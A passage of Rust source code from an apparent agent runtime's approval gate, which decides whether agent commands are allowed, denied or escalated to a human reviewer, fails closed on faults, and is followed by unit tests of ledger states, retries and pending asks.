    ledger_flows: &SharedLedgerFlowBus,
    config: &super::gate_policy::GateConfigLoad,
    judge: Option<&crate::council::gate::JudgeVerdict>,
    force_human: bool,
    remote_mode: Option<crate::runtime::remote_run::RemoteRequestMode>,
    judge_recorded: &std::sync::OnceLock<Vec<u8>>,
    record: &(dyn Fn(&rusqlite::Connection, &str) -> crate::kernel_db::KernelDbResult<()> + Send + Sync),
) -> GateOutcome {
    let db = kernel.kernel_db();
    let approval_span = tracing::Span::current();
    if let Some(context) = caller.inv.context_id {
        approval_span.record("context.id", context.to_string());
    }
    // An archived context does not admit new gate work. This is the second of
    // two checks; `kj ledger` refuses to ANSWER an archived context's ask,
    // and this one refuses to act on an answer, because a context can be
    // archived in the gap between the two. Neither check covers the other.
    //
    // `Unavailable`, not `Denied`: nobody decided anything here. The
    // distinction is the one this whole lane exists to keep.
    if let Some(context_id) = caller.inv.context_id {
        let context = {
            let db = db.lock();
            db.get_context(context_id)
        };
        match context {
            Ok(Some(row)) if row.is_archived() => {
                return GateOutcome::unavailable_without_row(format!(
                    "context {} is archived — archived contexts retain accepted work but do not authorize new work; nothing was run and no ask was recorded",
                    context_id.short()
                ));
            }
            Ok(Some(_)) => {}
            Ok(None) => {
                return GateOutcome::unavailable_without_row(format!(
                    "context {} was not found — the approval gate cannot authorize work without its target; nothing was run and no ask was recorded",
                    context_id.short()
                ));
            }
            Err(error) => {
                return GateOutcome::unavailable_without_row(format!(
                    "approval gate could not read context {}: {error} (fail-closed — nothing was run and no ask was recorded)",
                    context_id.short()
                ));
            }
        }
    }

    let config = match config {
        Ok(config) => config,
        Err(e) => {
            return GateOutcome::unavailable_without_row(format!(
                "approval gate refused: {e} (fail-closed — this is a config fault, not a \
                 decision)"
            ));
        }
    };
    let performer = match super::gate_policy::performer_of(&db.lock(), caller.inv.context_id) {
        Ok(performer) => performer,
        Err(reason) => return GateOutcome::unavailable_without_row(reason),
    };
    let layers = super::gate_policy::Layers {
        config,
        performer: performer.as_ref(),
    };

    let context = caller_context_bytes(caller);
    let principal = caller.inv.principal_id.as_bytes().to_vec();
    let digests: Vec<String> = spec
        .statements
        .iter()
        .map(|s| statement_digest(spec.origin, &s.rendered))
        .collect();
    let digest_refs: Vec<&str> = digests.iter().map(String::as_str).collect();

    let scripted = match caller.inv.context_id {
        Some(context) => crate::council::evidence::statements_running_scripts(kernel, context, &spec.planned).await,
        None => Default::default(),
    };

    // 1. Gate policy (deny short-circuits; full allow auto-allows; otherwise escalate).
    let policy = {
        let db = db.lock();
        let mut policy = match super::gate_policy::evaluate(
            &db,
            &spec,
            super::gate_policy::RuleCaller::of(caller),
            layers,
        ) {
            Ok(policy) => policy,
            Err(e) => {
                return GateOutcome::unavailable_without_row(format!(
                    "approval gate could not read its rules: {e} (fail-closed — this is a \
                     ledger fault, not a decision)"
                ));
            }
        };
        uncover_script_statements(&db, &mut policy, &spec, caller.inv.actor_id, &scripted);
        if let Some(judge) = judge.filter(|c| c.allows()) {
            let held = ask_holding_submission(&db, &spec, caller)
                .map(|held| held.map(|id| (id, "an earlier ask holds this submission")))
                .and_then(|held| match held {
                    Some(held) => Ok(Some(held)),
                    None => approved_run_unsettled(&db, &spec, caller)
                        .map(|run| run.map(|id| (id, "the approval worker has not finished running this command"))),
                });
            match held {
                Ok(None) => policy.apply_judge_allow(&judge.spec, judge.is_council(), |i| judge_key(&spec, i, judge)),
                Ok(Some((request_id, why))) => tracing::info!(
                    ask.held_by = %request_id,
                    "{why}; the judge's allow is not applied"
                ),
                Err(e) => {
                    return GateOutcome::unavailable_without_row(format!(
                        "approval gate could not check for an earlier ask or an unsettled approved run: {e} \
                         (fail-closed — this is a ledger fault, not a decision)"
                    ));
                }
            }
        }
        policy
    };
    // Only a person answers a change to kaijutsu itself, whether a verb raised
    // it (kj/person.rs) or every judge found it: no rule or tier allows it,
    // and it goes to the person at the top of the context's supervisor chain.
    let judged_for_a_person = judge.is_some_and(|judge| judge.for_a_person);
    let for_a_person =
        force_human || judged_for_a_person || (spec.origin == Origin::KjVerb && spec.tool == super::person::PERSON_TOOL);
    let verdict = match policy.verdict() {
        AskVerdict::Allow if for_a_person => AskVerdict::Escalate,
        verdict => verdict,
    };

    // The policy may have changed since PreCall read it. Refuse here, before
    // an earlier answer is redeemed or an ask is stored.
    if matches!(verdict, AskVerdict::Escalate) && super::yield_intent::in_program(&spec.planned) {
        return GateOutcome::yield_not_allowed();
    }

    let guarded_mode = remote_mode.filter(|mode| mode.review().is_some());
    // Commit answers belong only to their stored execution, not to a retry
    // with matching text. Result-review answers also have their own owner.
    if guarded_mode.is_none() && matches!(verdict, AskVerdict::Escalate) && spec.origin != Origin::HookResult {
        let answered = {
            let db = db.lock();
            let redeem = |db: &KernelDb| -> KernelDbResult<_> {
                let found = approval_ledger::ask::find_redeemable(
                    db.conn_for_ledger(), &digest_refs, &spec.authorized_label,
                    Some(context.as_slice()), Some(principal.as_slice()), caller.inv.actor_id.as_bytes(),
                )?;
                let Some((request_id, status)) = found else { return Ok(None); };
                let row = db.get_approval(&request_id)?
                    .ok_or_else(|| approval_ledger::error::LedgerError::NotFound(request_id.clone()))?;
                if answer_is_held(db, &request_id, &row, status)? { return Ok(Some((request_id, status, row, true, None))); }
                let reason = if status == ApprovalStatus::Denied {
                    approval_ledger::ask::denial_reason(db.conn_for_ledger(), &request_id)?
                } else { None };
                Ok(db.redeem_ask(&request_id)?.then_some((request_id, status, row, false, reason)))
            };
            match caller.inv.context_id {
                Some(context_id) => {
                    match require_live_context_for_gate(&db, context_id) {
                        Ok(()) => redeem(&db),
                        Err(error) => Err(error),
                    }
                }
                None => redeem(&db),
            }
        };
        match answered {
            Ok(Some((request_id, _, row, true, _))) => {
                return GateOutcome::unavailable_without_row(if row.exec_source.is_some() {
                    format!("Approval {request_id} runs its command once, in the approval worker. \
                             No new command ran. Read its status with kj wait --ask '{request_id}'.")
                } else {
                    format!("Approval {request_id} belongs to its original invocation. No new command ran. \
                             Read its status with kj wait --ask '{request_id}'.")
                });
            }
            Ok(Some((request_id, status, row, false, reason))) => {
                approval_span.record("ask.id", request_id.as_str());
                {
                    if let Some(id) = PrincipalId::try_from_slice(&row.principal_id) {
                        approval_span.record("principal.id", id.to_string());
                    }
                    if let Some(id) = row.actor_id.as_deref().and_then(PrincipalId::try_from_slice) {
                        approval_span.record("actor.id", id.to_string());
                    }
                    if let Some(id) = row.reviewer_id.as_deref().and_then(PrincipalId::try_from_slice) {
                        approval_span.record("reviewer.id", id.to_string());
                    }
                    if let Some(id) = ContextId::try_from_slice(&row.context_id) {
                        approval_span.record("context.id", id.to_string());
                    }
                }
                tracing::info!(decision.status = %status, "replaying a durable approval decision");
                announce_ledger_change(db, ledger_flows);
                let allowed = status.is_allowed();
                // The directory this ask was raised in, read back off the
                // row that has outlived whatever process raised it.
                // Surfaced only on an allow: a denial runs nothing, so it
                // has no directory to run in.
                let cwd = if allowed { ShellCwd::Captured(row.cwd.map(PathBuf::from)) } else { ShellCwd::Context };
                let check = match approved_check(&db.lock(), &request_id) {
                    Ok(check) => check,
                    Err(why) => return GateOutcome::unavailable_without_row(why),
                };
                return GateOutcome {
                    verdict: if allowed { GateVerdict::Allowed } else { GateVerdict::Denied },
                    ask: Some(ask_ref(request_id, status)),
                    cwd,
                    reason: if allowed {
                        "an approval was already given for this exact request; \
                         it is now spent"
                            .to_string()
                    } else {
                        crate::runtime::approval_resume::with_denial_reason(
                            "this exact request was already denied by its assigned reviewer".into(), reason.as_deref(),
                        )
                    },
                    check,
                };
            }
            // No answer waiting is the ordinary path — ask the assigned reviewer.
            Ok(None) => {}
            Err(e) => {
                return GateOutcome::unavailable_without_row(format!(
                    "approval gate could not check for an answer already given: {e} \
                     (fail-closed — this is a ledger fault, not a decision)"
                ));
            }
        }
    }

    // 2b. Spend an unredeemed allow on a retry now covered by a rule/tier.
    if guarded_mode.is_none() && matches!(verdict, AskVerdict::Allow) && spec.origin != Origin::HookResult {
        let spent = {
            let db = db.lock();
            let spend = || -> KernelDbResult<Option<String>> {
                let found = approval_ledger::ask::find_redeemable(
                    db.conn_for_ledger(), &digest_refs, &spec.authorized_label,
                    Some(context.as_slice()), Some(principal.as_slice()), caller.inv.actor_id.as_bytes(),
                )?;
                let Some((request_id, status)) = found else { return Ok(None); };
                if !status.is_allowed() { return Ok(None); }
                let row = db.get_approval(&request_id)?
                    .ok_or_else(|| approval_ledger::error::LedgerError::NotFound(request_id.clone()))?;
                if answer_is_held(&db, &request_id, &row, status)? { return Ok(None); }
                Ok(db.redeem_ask(&request_id)?.then_some(request_id))
            };
            spend()
        };
        match spent {
            Ok(Some(request_id)) => {
                tracing::info!(ask.spent = %request_id, "a covered call spent the answer that waited for it");
                announce_ledger_change(db, ledger_flows);
            }
            Ok(None) => {}
            Err(e) => {
                return GateOutcome::unavailable_without_row(format!(
                    "approval gate could not spend the answer this call uses: {e} \
                     (fail-closed — this is a ledger fault, not a decision)"
                ));
            }
        }
    }

    // The approval worker has no live Console channel or current shell
    // context to recheck. Never give it executable source from a console draft.
    let scoped_shell = spec.origin == Origin::Hook && spec.exec_source.is_some()
        && matches!(caller.inv.console_verb_scope, crate::invocation::ConsoleVerbScope::OwnRootDraft(_));
    if scoped_shell && matches!(verdict, AskVerdict::Escalate) {
        return GateOutcome::unavailable_without_row(
            "This console draft needs approval before execution. No ask was opened and nothing ran; use a standalone :kj command if applicable.".into());
    }

    // Read before the row commits, so the directory recorded is the one the
    // ask was raised in rather than one a later `cd` moved to.
    let (mut ask, remote) = match build_ask(kernel, caller, &spec, remote_mode).await {
        Ok(ask) => ask,
        Err(error) => return GateOutcome::unavailable_without_row(format!(
            "approval gate could not capture command inputs: {error}")),
    };
    if let Some(mode) = guarded_mode {
        let (Some(submission), Some(context), Some(source)) = (&remote, caller.inv.context_id, &ask.exec_source) else {
            return GateOutcome::unavailable_without_row("the commit lost its reviewed execution placement; no ask was opened and nothing ran".into());
        };
        let request = submission.request("ask-review".into(), source.clone(), ask.exec_stdin.clone(), spec.tool == "shell_readonly", mode);
        match crate::runtime::commit_guard::verified_request(kernel, context, caller.inv.actor_id, submission, &request, mode.review()).await {
            Ok(Some(_)) => {}
            Ok(None) => return GateOutcome::unavailable_without_row("the command does not match its commit review; no ask was opened and nothing ran".into()),
            Err(why) => return GateOutcome::unavailable_without_row(why),
        }
    }
    if let Some(judge) = judge {
        ask.signals.extend(judge.signals());
        ask.description = format!("{}\n\n{}", ask.description, judge.note());
    }

    if scoped_shell {
        ask.exec_source = None;
        ask.exec_stdin = None;
    }

    // 3. Durable before asked — the row commits before anyone is told. A
    //    policy decision commits with its row (`decided_by` None and
    //    `auto_reason` mark it), so no reader ever sees that row pending
    //    and no reviewer can answer it in place of the policy.
    let decided = match verdict {
        AskVerdict::Allow => Some(true),
        AskVerdict::Deny => Some(false),
        AskVerdict::Escalate => None,
    };
    let auto_reason = decided.map(|allow| policy.describe(&spec.statements, allow));
    let mut decided_row = None;
    let request_id = {
        let db = db.lock();
        let context = match caller.inv.context_id {
            Some(context) => context,
            None => return GateOutcome::unavailable_without_row("approval gate could not resolve reviewer: approval asks require a context".into()),
        };
        if let Err(error) = require_live_context_for_gate(&db, context) {
            return GateOutcome::unavailable_without_row(format!(
                "approval gate could not admit context {context}: {error} (fail-closed — nothing was run and no ask was recorded)"
            ));
        }
        if let Some(mode) = guarded_mode {
            let Some(submission) = &remote else {
                return GateOutcome::unavailable_without_row("the commit lost its reviewed execution placement; no ask was opened and nothing ran".into());
            };
            if let Err(why) = crate::runtime::commit_guard::authorize(kernel, &db, context, caller.inv.actor_id, submission) {
                return GateOutcome::unavailable_without_row(why);
            }
            let online = kernel.execution().info_for_binding(&submission.binding);
            if online.as_ref().map(|info| info.boot_id) != mode.review().map(|review| review.boot_id) {
                return GateOutcome::unavailable_without_row("the reviewed execution provider changed; nothing ran. Send the command again.".into());
            }
            // A retry may have inspected a different checkout. Keep an earlier
            // active ask with its owner instead of starting a competing run.
            if verdict != AskVerdict::Deny && let Some(source) = spec.exec_source.as_deref() {
                match crate::shell_operations::ShellOperationRegistry::active_commit_ask_in(&db, context, source) {
                    Ok(Some(id)) => return GateOutcome::unavailable_without_row(format!(
                        "Approval {id} owns an earlier commit submission. No new command ran. Read its status with kj wait --ask '{id}'.")),
                    Ok(None) => {}
                    Err(_) => return GateOutcome::unavailable_without_row("the gate could not check for an earlier commit approval; nothing ran".into()),
                }
            }
        }
        // A self-confirmation names the actor as its own reviewer: the row
        // is raised, and only that actor may answer it
        // (`docs/approval-identity.md`).
        let reviewer = if for_a_person {
            match db.live_lineage_root(context) {
                Ok(Some(person)) => person,
                Ok(None) => return GateOutcome::unavailable_without_row(format!(
                    "context {context} has no person at the top of its supervisor chain, so nobody can allow this"
                )),
                Err(error) => return GateOutcome::unavailable_without_row(format!("approval gate could not find a person to ask: {error}")),
            }
        } else {
            match db.route_review(crate::kernel_db::ReviewQuery::ask(context, caller.inv.actor_id)) {
                Ok(resolved) => resolved.reviewer(),
                Err(error) => return GateOutcome::unavailable_without_row(format!("approval gate could not resolve reviewer: {error}")),
            }
        };
        // Another drive can own the context's current epoch before this call
        // reaches the gate. An unpinned ask still settles but cannot resume it.
        ask.continuation_epoch = caller.inv.issuing_epoch();
        approval_span.record("reviewer.id", reviewer.to_string());
        let mut ask = ask;
        ask.reviewer_id = reviewer.as_bytes().to_vec();
        let tool_call = spec.tool_call;
        let admission_to_record = {
            use crate::kernel_db::{AdmissionKind, ApprovalAdmission};
            let performer_id = db.get_context(context).ok().flatten().and_then(|r| r.performer);
            let owner_id = db.live_lineage_root(context).ok().flatten();
            let key_fingerprint = kernel.session_key_fingerprint(caller.inv.session_id);
            let provider_id = match db.execution_binding(context) {
                Ok(Some(binding)) => match serde_json::to_string(&binding) {
                    Ok(id) => id,
                    Err(error) => return GateOutcome::unavailable_without_row(format!("could not record the execution binding: {error}")),
                },
                Ok(None) => String::new(),
                Err(error) => return GateOutcome::unavailable_without_row(format!("could not read the execution binding: {error}")),
            };
            let action_kind = crate::kernel_db::admission_action_kind(spec.origin).to_string();
            let kind = if kernel.session_holds_user_key(caller.inv.session_id)
                && owner_id == Some(caller.inv.principal_id)
            {
                AdmissionKind::OwnerUserKey
            } else if let (Some(fp), Some(owner)) = (key_fingerprint.as_deref(), owner_id)
                && kernel
                    .key_admission()
                    .is_some_and(|a| a.is_enrolled_key(caller.inv.principal_id, owner, fp).unwrap_or(false))
            {
                AdmissionKind::EnrolledKey
            } else if key_fingerprint.is_some()
                && owner_id.is_some_and(|owner| kernel.agent_enrolled_to(caller.inv.principal_id, owner))
            {
                AdmissionKind::EnrolledKey
            } else if performer_id == Some(caller.inv.principal_id) && key_fingerprint.is_some() {
                AdmissionKind::OwnContext
            } else if performer_id == Some(caller.inv.actor_id) && key_fingerprint.is_none() {
                AdmissionKind::KernelModel
            } else if performer_id == Some(caller.inv.principal_id) {
                AdmissionKind::OwnContext
            } else {
                AdmissionKind::KernelModel
            };
            ApprovalAdmission {
                kind,
                principal_id: caller.inv.principal_id,
                performer_id,
                key_fingerprint,
                owner_id,
                context_id: context,
                action_kind,
                provider_id,
            }
        };
        let mut decision_id = None;
        let recorded = |conn: &rusqlite::Connection, request: &str| {
            crate::kernel_db::record_approval_admission(conn, request, &admission_to_record)?;
            if let Some(call) = &tool_call {
                crate::kernel_db::record_approval_tool_call(conn, request, context, call)?;
            }
            if let Some(judge) = judge {
                decision_id = Some(judge.insert_within(conn, Some(request))?);
            }
            if judged_for_a_person {
                crate::kernel_db::record_approval_person_ask(conn, request)?;
            }
            record(conn, request)?;
            if let (Some(allow), Some(auto_reason)) = (decided, auto_reason.as_deref()) {
                decided_row = Some(approval_ledger::decide::decide(conn, request, approval_ledger::decide::DecideInput {
                    allow,
                    decided_by: None,
                    decided_option: None,
                    remember_scope: None,
                    auto_reason: Some(auto_reason),
                })?);
            }
            Ok(())
        };
        match db.create_approval_ask_recorded(&ask, spec.publishes_pair, recorded) {
            Ok(id) => {
                if let Some(decision) = decision_id {
                    judge_recorded.set(decision).expect("the gate records one judge decision per call");
                }
                #[cfg(test)]
                tests::ASK_COMMITTED.with(|seam| if let Some(seam) = seam.borrow_mut().as_mut() { seam(&db, &id) });
                id
            }
            Err(e) => return GateOutcome::unavailable_without_row(format!("approval gate could not record the ask: {e} (fail-closed — this is a ledger fault, not a decision)")),
        }
    };
    approval_span.record("ask.id", request_id.as_str());
    tracing::info!(policy.verdict = ?verdict, "approval ask recorded");

    // Both the ask row and any policy decision have committed by now.
    announce_ledger_change(db, ledger_flows);
    if let (Some(row), Some(auto_reason)) = (decided_row, auto_reason) {
        // A rule decision runs against current context state, without
        // redeeming a reviewer's captured directory.
        return GateOutcome {
            verdict: if row.status.is_allowed() { GateVerdict::Allowed } else { GateVerdict::Denied },
            ask: Some(ask_ref(request_id, row.status)),
            cwd: ShellCwd::Context,
            reason: auto_reason,
            check: Default::default(),
        };
    }

    // 4. Escalate: return the question, announced above so a client learns
    //    an answer is wanted the moment the row commits — an ask nothing
    //    points at is answerable and undiscoverable at once.
    GateOutcome {
        verdict: GateVerdict::Pending,
        ask: Some(ask_ref(request_id, ApprovalStatus::Pending)),
        cwd: ShellCwd::Context,
        reason: if spec.origin == Origin::HookResult {
            "Captured execution awaits review; approval continues result processing without running source again.".into()
        } else if spec.exec_source.is_some() {
            PENDING_REASON_EXECUTES.to_string()
        } else {
            PENDING_REASON_RETRY.to_string()
        },
        check: Default::default(),
    }
}

/// Whether an answer belongs to someone other than a caller's retry. An
/// allowed ask with a stored command runs only in the approval worker, with
/// the values its reviewer saw. A paired caller's answer waits for its pair.
/// A denial with neither reaches the retry as a denial.
fn answer_is_held(
    db: &KernelDb,
    request_id: &str,
    row: &approval_ledger::types::ApprovalRow,
    status: ApprovalStatus,
) -> KernelDbResult<bool> {
    Ok((row.exec_source.is_some() && status.is_allowed())
        || (db.approval_pair_expected(request_id)?
            && (row.exec_source.is_some() || !db.approval_pair_ready(request_id)?)))
}

#[cfg(test)]
mod tests {
    use crate::kj::test_helpers::SpanCapture;
    use crate::kj::test_helpers::character_row;

    /// `AskStatus` mirrors `ApprovalStatus` across a crate boundary, so the
    /// two can drift. Two things stop that, and only one of them is this
    /// test: `ask_status`'s match has no catch-all arm, so a NEW ledger
    /// variant fails the build rather than mapping to something wrong. What
    /// a compiler cannot catch is a SWAPPED pair — both arms exist and both
    /// typecheck — and that is what comparing the rendered names catches.
    ///
    /// Falsified by exchanging any two arms of `ask_status`.
    #[test]
    fn ask_status_matches_the_ledger_status_it_mirrors() {
        for status in [
            ApprovalStatus::Pending,
            ApprovalStatus::Claimed,
            ApprovalStatus::Allowed,
            ApprovalStatus::Denied,
            ApprovalStatus::Expired,
            ApprovalStatus::Abandoned,
        ] {
            assert_eq!(
                ask_status(status).as_str(),
                status.as_str(),
                "{status} crosses to the wire as a different state",
            );
        }
    }

    /// The ledger's two live states are the wire's two open states. A poll
    /// stops on everything else, so a mistake here loops forever or gives up
    /// on an answerable ask.
    #[test]
    fn the_open_ask_states_are_the_ledger_s_live_ones() {
        for status in [ApprovalStatus::Pending, ApprovalStatus::Claimed] {
            assert!(ask_status(status).is_open(), "{status} should still be answerable");
        }
        for status in [
            ApprovalStatus::Allowed,
            ApprovalStatus::Denied,
            ApprovalStatus::Expired,
            ApprovalStatus::Abandoned,
        ] {
            assert!(!ask_status(status).is_open(), "{status} is terminal");
            assert!(status.is_terminal(), "the ledger agrees {status} is terminal");
        }
    }
    use super::*;
    use crate::kernel_db::ContextShellRow;
    use crate::kj::test_helpers::{
        caller_with_context, register_context, registered_caller, test_caller,
        test_dispatcher_with_timeouts,
    };
    use kaijutsu_types::TimeoutPolicy;

    type AskCommittedSeam = Box<dyn FnMut(&KernelDb, &str)>;

    thread_local! {
        /// Runs with the database guard held as soon as a gate's ask row
        /// commits, the first moment another reader can see the row.
        pub(super) static ASK_COMMITTED: std::cell::RefCell<Option<AskCommittedSeam>> =
            const { std::cell::RefCell::new(None) };
    }

    fn cc_spec(target: &str) -> GateSpec {
        GateSpec {
            publishes_pair: false, tool_call: None, origin: Origin::KjVerb,
            instance: "builtin.kj".into(),
            tool: "cc.send".into(),
            hook_id: None,
            description: format!("send a cross-session message to CC session {target:?}"),
            authorized_label: target.to_string(),
            statements: vec![GatedStatement {
                rendered: "kj cc send ${TARGET} ${MESSAGE}".into(),
                statement_kind: "kj_verb".into(),
                vars: vec![
                    ("TARGET".into(), VarBinding::Bound),
                    ("MESSAGE".into(), VarBinding::Free),
                ],
                source_index: None,
            }],
            exec_source: None,
            exec_stdin: None,
            planned: Vec::new(),
        }
    }

    /// A spec with TWO statements — the `shell_write` shape, exercised here
    /// without depending on `crate::kj::shell_gate` so this module's tests
    /// stay a pure test of `run_gate`'s composition, not of the planner.
    fn two_statement_spec(label: &str, first: &str, second: &str, second_index: usize) -> GateSpec {
        GateSpec {
            publishes_pair: false, tool_call: None, origin: Origin::ShellGate,
            instance: "builtin.shell_write".into(),
            tool: "shell_write".into(),
            hook_id: None,
            description: format!("shell_write: {first:?}; {second:?}"),
            authorized_label: label.to_string(),
            statements: vec![
                GatedStatement {
                    rendered: first.to_string(),
                    statement_kind: "command".into(),
                    vars: vec![],
                    source_index: Some(second_index - 1),
                },
                GatedStatement {
                    rendered: second.to_string(),
                    statement_kind: "command".into(),
                    vars: vec![],
                    source_index: Some(second_index),
                },
            ],
            exec_source: None,
            exec_stdin: None,
            planned: Vec::new(),
        }
    }
    async fn gate_dispatcher() -> crate::kj::KjDispatcher {
        test_dispatcher_with_timeouts(TimeoutPolicy::default()).await
    }

    /// The one pending ask, for a test that has just escalated exactly one.
    fn pending_id(d: &crate::kj::KjDispatcher) -> String {
        let db = d.kernel_db.lock();
        approval_ledger::ask::list_pending(db.conn_for_ledger())
            .unwrap()
            .first()
            .expect("an escalated gate must leave a pending ask")
            .request_id
            .clone()
    }

    /// Answer an ask the way a human in another shell does — a DIFFERENT
    /// principal from the one that asked, via claim-then-decide.
    fn answer(d: &crate::kj::KjDispatcher, request_id: &str, allow: bool) {
        let answerer = {
            let db = d.kernel_db.lock();
            let ask = approval_ledger::ask::get_approval(db.conn_for_ledger(), request_id)
                .unwrap()
                .expect("ask exists");
            kaijutsu_types::PrincipalId::try_from_slice(
                ask.reviewer_id.as_deref().expect("new asks snapshot a reviewer"),
            )
            .expect("reviewer is a principal id")
        };
        let from = kaijutsu_types::ContextId::new();
        let db = d.kernel_db.lock();
        approval_ledger::claim::claim(db.conn_for_ledger(), request_id, answerer.as_bytes())
            .unwrap();
        approval_ledger::decide::decide_with_denial_reason(
            db.conn_for_ledger(),
            request_id,
            approval_ledger::decide::DecideInput {
                allow,
                decided_by: Some(approval_ledger::decide::Answerer {
                    principal: answerer.as_bytes(),
                    context: Some(from.as_bytes()),
                }),
                decided_option: Some(if allow { "allow_once" } else { "deny" }),
                remember_scope: None,
                auto_reason: None,
            },
            (!allow).then_some("Use the generated report instead."),
        )
        .unwrap();
    }

    #[tokio::test]
    async fn gate_and_replay_spans_use_durable_distinct_identities() {
        use tracing::instrument::WithSubscriber;
        use tracing_subscriber::layer::SubscriberExt;

        let spans = SpanCapture::named("approval.gate");
        let dispatch = tracing::Dispatch::new(tracing_subscriber::registry().with(spans.clone()));
        let d = gate_dispatcher().await;
        let requester = PrincipalId::new();
        let actor = PrincipalId::new();
        let reviewer = PrincipalId::new();
        let context = register_context(&d, Some("trace-context"), None, requester);
        {
            let db = d.kernel_db.lock();
            db.insert_character(&crate::kernel_db::CharacterRow {
                rc_dir: Some("actor".into()),
                ..character_row(reviewer, "trace-reviewer")
            }).unwrap();
            db.assign_test_review(context, Some(actor), Some(reviewer)).unwrap();
        }
        let caller = KjCaller {
            privileged: true,
            ..KjCaller::new(crate::invocation::Invocation::new(requester, Some(context), kaijutsu_types::SessionId::new()).with_actor(actor, Some(reviewer)))
        };
        let pending = async {
            tracing::callsite::rebuild_interest_cache();
            run_gate(d.kernel(), &caller, cc_spec("trace"), d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await
        }.with_subscriber(dispatch.clone()).await;
        let request_id = pending.ask.expect("gate asks").request_id;
        spans.clear();
        answer(&d, &request_id, true);

        let mut changed = caller.clone();
        changed.inv.reviewer_id = Some(PrincipalId::new());
        let replay = async {
            tracing::callsite::rebuild_interest_cache();
            run_gate(d.kernel(), &changed, cc_spec("trace"), d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await
        }.with_subscriber(dispatch.clone()).await;
        assert!(replay.allowed());

        {
            let spans = spans.fields();
            assert_eq!(spans.len(), 1, "only the replay gate span remains captured");
            let replay = spans.first().expect("replay gate span");
            assert_eq!(replay.get("principal.id"), Some(&requester.to_string()));
            assert_eq!(replay.get("actor.id"), Some(&actor.to_string()));
            assert_eq!(replay.get("reviewer.id"), Some(&reviewer.to_string()));
            assert_eq!(replay.get("context.id"), Some(&context.to_string()));
            assert!(!replay.contains_key("actor.name"));
            assert!(!replay.contains_key("reviewer.name"));
        }
        spans.clear();
        let mut unassigned = caller;
        unassigned.inv.reviewer_id = None;
        let unavailable = async {
            tracing::callsite::rebuild_interest_cache();
            run_gate(
            d.kernel(),
            &unassigned,
            cc_spec("unassigned"),
            d.kernel.ledger_flows(),
            &Err(crate::kj::gate_policy::GateConfigError::Parse("bad".into())),
        ).await }
        .with_subscriber(dispatch)
        .await;
        assert_eq!(unavailable.verdict, GateVerdict::Unavailable);
        let spans = spans.fields();
        let fields = spans.first().expect("fault gate span");
        assert!(!fields.contains_key("reviewer.id"), "unassigned reviewer stays unset");
    }

    #[tokio::test]
    async fn approval_wake_belongs_to_its_issuer_not_the_latest_drive() {
        for pinned in [false, true] {
            let d = gate_dispatcher().await;
            let mut caller = registered_caller(&d);
            let context = caller.inv.context_id.unwrap();
            let old = d.kernel_db().lock().begin_continuation(context, 100).unwrap().epoch;
            caller.inv.bind_turn(kaijutsu_types::TurnId::new(), pinned.then_some(old));
            let newer = d.kernel_db().lock().begin_continuation(context, 200).unwrap().epoch;
            assert_ne!(old, newer);
            let outcome = run_gate(d.kernel(), &caller, cc_spec("pending"), d.kernel.ledger_flows(),
                &crate::kj::gate_policy::no_config()).await;
            let ask = outcome.ask.expect("a durable ask");
            let row = d.kernel_db().lock().get_approval(&ask.request_id).unwrap().unwrap();
            assert_eq!(row.continuation_epoch, pinned.then_some(old));
        }
    }

    #[tokio::test]
    async fn a_yield_a_key_asks_about_is_refused_without_a_row() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let asked = Ok(crate::kj::gate_policy::GateConfig::parse("[global]\nask = [\"kj yield\"]\n").unwrap());
        for source in ["kj yield --inert --reason wait", "echo ready; kj yield --done --feedback x"] {
            let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
            let outcome = run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(),
                &asked).await;
            assert_eq!(outcome.verdict, GateVerdict::Denied, "{source}: {}", outcome.reason);
            assert!(outcome.ask.is_none() && outcome.reason.contains("kj yield"), "{source}: {}", outcome.reason);
        }
        let db = d.kernel_db().lock();
        assert!(db.list_unresolved_asks().unwrap().is_empty());
        assert!(approval_ledger::ask::list_history(db.conn_for_ledger(), 10).unwrap().is_empty());
    }

    #[tokio::test]
    async fn an_escalated_gate_returns_pending_and_leaves_a_durable_row() {
        let d = gate_dispatcher().await;
        let mut caller = test_caller();
        caller.inv.context_id = Some(crate::kj::test_helpers::register_rooted_context(&d, Some("gate-caller"), caller.inv.principal_id));
        let outcome = run_gate(
            d.kernel(),
            &caller,
            cc_spec("kaijutsu-chan"),
            d.kernel.ledger_flows(),
            &crate::kj::gate_policy::no_config(),
        )
        .await;

        assert!(!outcome.allowed(), "an unanswered gate must not open");
        assert_eq!(
            outcome.verdict,
            GateVerdict::Pending,
            "nobody answered, so nothing was decided and nothing failed — the \
             question is simply open"
        );
        let ask = outcome.ask.as_ref().expect("an escalated ask has a row");
        assert_eq!(ask.status, AskStatus::Pending);
        assert!(!ask.request_id.is_empty());
        assert!(outcome.reason.contains("kj ledger allow"));

        // Guarantee 1, verified from the outside: the row is on disk,
        // still answerable, and carries the RAW typed label (finding #3).
        let db = d.kernel_db.clone();
        let db = db.lock();
        let row = approval_ledger::ask::get_approval(db.conn_for_ledger(), &ask.request_id)
            .unwrap()
            .expect("the ask row must exist after the gate returns");
        assert_eq!(row.status, ApprovalStatus::Pending);
        assert_eq!(row.authorized_label.as_deref(), Some("kaijutsu-chan"));
        assert_eq!(row.origin, Origin::KjVerb);
    }

    #[tokio::test]
    async fn retry_cannot_redeem_an_answer_owned_by_a_paired_invocation() {
        for executable in [false, true] {
            let d = gate_dispatcher().await;
            let caller = registered_caller(&d);
            let spec = || {
                let mut spec = if executable { crate::kj::shell_gate::build_shell_gate_spec("echo paired").unwrap() }
                    else { cc_spec("paired-retry") };
                spec.publishes_pair = true;
                spec
            };
            let first = run_gate(d.kernel(), &caller, spec(), d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;
            assert_eq!(first.verdict, GateVerdict::Pending);
            let id = first.ask.unwrap().request_id;
            answer(&d, &id, true);
            let retry = run_gate(d.kernel(), &caller, spec(), d.kernel.ledger_flows(), &crate::kj::gate_policy::no_config()).await;
            assert_eq!(retry.verdict, GateVerdict::Unavailable, "a second invocation cannot take the original caller's answer");
            assert!(retry.ask.is_none(), "the retry must not try to relink the original ask to its own pair");
            assert!(retry.reason.contains(&id));
            assert!(approval_ledger::ask::redeemed_at(d.kernel_db.lock().conn_for_ledger(), &id).unwrap().is_none());
            assert_eq!(d.kernel_db.lock().undelivered_answers().unwrap().len(), 1);
            let context = caller.inv.context_id.unwrap();
